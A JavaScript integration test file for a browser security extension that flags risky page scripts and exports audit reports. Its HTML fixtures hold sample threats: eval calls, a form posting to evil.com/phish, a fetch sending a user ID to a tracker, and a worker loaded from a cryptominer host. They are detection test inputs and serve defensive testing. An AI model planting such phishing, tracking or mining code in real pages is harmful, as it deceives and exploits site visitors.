const Analyzer = require('../src/analyzer');
const Storage = require('../src/utils/storage');
const BrowserAPI = require('../src/utils/browser-api');
const TechnologyDetector = require('../src/technology-detector');
const AuditorReporter = require('../src/auditor-reporter');

describe('Integration Tests', () => {
  describe('Full Analysis Pipeline', () => {
    test('should complete full analysis flow', async () => {
      const html = `
        <html>
          <head>
            <script src="https://code.jquery.com/jquery.js"></script>
          </head>
          <body>
            <script>eval("malicious code");</script>
            <form action="https://evil.com/phish"></form>
          </body>
        </html>
      `;

      const analyzer = new Analyzer();
      const results = analyzer.analyze(html, { protectionLevel: 'strict' });

      expect(results).toHaveProperty('riskScore');
      expect(results).toHaveProperty('findings');
      expect(results.riskScore).toBeGreaterThan(0);
    });

    test('should detect technologies and analyze together', () => {
      const html = `
        <script src="https://code.jquery.com/jquery.js"></script>
        <div class="btn btn-primary"></div>
        <script>eval("code");</script>
      `;
      const scripts = [];

      const analyzer = new Analyzer();
      const detector = new TechnologyDetector();

      const analysis = analyzer.analyze(html, {});
      const techs = detector.detect(html, scripts);

      expect(analysis.findings.length).toBeGreaterThan(0);
      expect(techs.length).toBeGreaterThan(0);
    });

    test('should generate complete audit report', () => {
      const html = `
        <script>
          eval("var x = 1");
          navigator.geolocation.getCurrentPosition();
        </script>
        <form action="https://external.com"></form>
      `;

      const analyzer = new Analyzer();
      const detector = new TechnologyDetector();

      const results = analyzer.analyze(html, {});
      const techs = detector.detect(html, []);

      const reporter = new AuditorReporter(results, techs);
      const report = reporter.generateAuditReport();

      expect(report.summary.riskScore).toBeDefined();
      expect(report.findings).toBeDefined();
      expect(report.technologies).toBeDefined();
    });
  });

  describe('Storage Integration', () => {
    test('should save and retrieve analysis results', async () => {
      const storage = new Storage();
      const domain = 'example.com';
      const riskScore = 50;
      const findings = [
        { title: 'Test Finding', severity: 'HIGH' },
      ];

      chrome.storage.local.get.mockResolvedValue({});
      chrome.storage.local.set.mockResolvedValue(undefined);

      await storage.saveAnalysisResult(domain, riskScore, findings);

      expect(chrome.storage.local.set).toHaveBeenCalled();
    });

    test('should manage per-site configurations', async () => {
      const storage = new Storage();
      const domain = 'example.com';
      const config = {
        protectionLevel: 'strict',
        excludeImages: true,
      };

      chrome.storage.local.set.mockResolvedValue(undefined);

      await storage.savePerSiteConfig(domain, config);

      expect(chrome.storage.local.set).toHaveBeenCalled();
    });

    test('should handle trust ratings', async () => {
      const storage = new Storage();
      const domain = 'example.com';

      chrome.storage.local.set.mockResolvedValue(undefined);

      await storage.setTrustRating(domain, 4);

      expect(chrome.storage.local.set).toHaveBeenCalled();
    });
  });

  describe('Pattern Matching across Categories', () => {
    test('should detect multiple threat categories', () => {
      const analyzer = new Analyzer();
      const html = `
        <script>
          eval("code");
          navigator.geolocation.getCurrentPosition();
          fetch("https://tracker.com/track?user=" + userId);
          new Worker("https://cryptominer.com/worker.js");
        </script>
      `;

      const results = analyzer.analyze(html, {});

      expect(results.findings.length).toBeGreaterThanOrEqual(1);
    });

    test('should identify both obvious and subtle threats', () => {
      const analyzer = new Analyzer();
      const html = `
        <script>
          eval("var x = 1");
          var str = "e" + "val" + "()";
          navigator.geolocation.getCurrentPosition();
        </script>
      `;

      const results = analyzer.analyze(html, {});

      expect(results.findings.length).toBeGreaterThanOrEqual(1);
      expect(results.riskScore).toBeGreaterThan(0);
    });
  });

  describe('Report Export Integration', () => {
    test('should export analysis in JSON format', () => {
      const analyzer = new Analyzer();
      const detector = new TechnologyDetector();

      const html = '<script>eval("x");</script>';

      const results = analyzer.analyze(html, {});
      const techs = detector.detect(html, []);

      const reporter = new AuditorReporter(results, techs);
      const json = reporter.exportJSON();

      expect(typeof json).toBe('string');
      expect(() => JSON.parse(json)).not.toThrow();
    });

    test('should export analysis in CSV format', () => {
      const analyzer = new Analyzer();
      const detector = new TechnologyDetector();

      const html = '<script>eval("x");</script>';

      const results = analyzer.analyze(html, {});
      const techs = detector.detect(html, []);

      const reporter = new AuditorReporter(results, techs);
      const csv = reporter.exportCSV();

      expect(typeof csv).toBe('string');
      expect(csv.length).toBeGreaterThan(0);
    });

    test('should export analysis in HTML format', () => {
      const analyzer = new Analyzer();
      const detector = new TechnologyDetector();

      const html = '<script>eval("x");</script>';

      const results = analyzer.analyze(html, {});
      const techs = detector.detect(html, []);

      const reporter = new AuditorReporter(results, techs);
      const htmlReport = reporter.exportHTML();

      expect(typeof htmlReport).toBe('string');
      expect(htmlReport).toContain('<!DOCTYPE html>');
    });

    test('should export analysis in SARIF format', () => {
      const analyzer = new Analyzer();
      const detector = new TechnologyDetector();

      const html = '<script>eval("x");</script>';

      const results = analyzer.analyze(html, {});
      const techs = detector.detect(html, []);

      const reporter = new AuditorReporter(results, techs);
      const sarif = reporter.exportSARIF();

      expect(typeof sarif).toBe('string');
      expect(() => JSON.parse(sarif)).not.toThrow();
    });
  });

  describe('Cross-Browser Compatibility', () => {
    test('should work with both Chrome and Firefox APIs', async () => {
      const browserAPI = new BrowserAPI();

      expect(
        browserAPI.isChrome || browserAPI.isFirefox
      ).toBe(true);
    });

    test('should provide consistent interface regardless of browser', () => {
      const browserAPI = new BrowserAPI();

      expect(typeof browserAPI.getFromStorage).toBe('function');
      expect(typeof browserAPI.setInStorage).toBe('function');
      expect(typeof browserAPI.sendMessage).toBe('function');
      expect(typeof browserAPI.getMessage).toBe('function');
    });
  });

  describe('Performance under Load', () => {
    test('should handle large HTML documents', () => {
      const analyzer = new Analyzer();
      const largeHtml = '<script>' + 'var x = 1;'.repeat(5000) + '</script>';

      const startTime = Date.now();
      const results = analyzer.analyze(largeHtml, {});
      const duration = Date.now() - startTime;

      expect(results).toHaveProperty('riskScore');
      expect(duration).toBeLessThan(5000); // Should complete in less than 5 seconds
    });

    test('should handle many patterns efficiently', () => {
      const analyzer = new Analyzer();
      const html = `
        <script>
          eval("x"); eval("y"); eval("z");
          fetch("url1"); fetch("url2"); fetch("url3");
          navigator.geolocation.getCurrentPosition();
        </script>
      `;

      const startTime = Date.now();
      const results = analyzer.analyze(html, {});
      const duration = Date.now() - startTime;

      expect(results.findings.length).toBeGreaterThan(0);
      expect(duration).toBeLessThan(2000);
    });
  });

  describe('Error Recovery', () => {
    test('should recover from malformed HTML', () => {
      const analyzer = new Analyzer();
      const malformedHtml = '<script>< invalid >';

      expect(() => {
        analyzer.analyze(malformedHtml, {});
      }).not.toThrow();
    });

    test('should handle undefined configuration', () => {
      const analyzer = new Analyzer();
      const html = '<script>eval("x")</script>';

      expect(() => {
        analyzer.analyze(html, undefined);
      }).not.toThrow();
    });

    test('should continue analysis even with partial failures', () => {
      const analyzer = new Analyzer();
      const html = '<script>eval("x"); var y = z;</script>';

      const results = analyzer.analyze(html, {});

      expect(results).toHaveProperty('riskScore');
      expect(results).toHaveProperty('findings');
    });
  });

  describe('Data Consistency', () => {
    test('should maintain consistent risk scores', () => {
      const analyzer = new Analyzer();
      const html = '<script>eval("code")</script>';

      const result1 = analyzer.analyze(html, {});
      const result2 = analyzer.analyze(html, {});

      expect(result1.riskScore).toBe(result2.riskScore);
    });

    test('should maintain consistent findings list', () => {
      const analyzer = new Analyzer();
      const html = '<script>eval("code")</script>';

      const result1 = analyzer.analyze(html, {});
      const result2 = analyzer.analyze(html, {});

      expect(result1.findings.length).toBe(result2.findings.length);
    });
  });
});
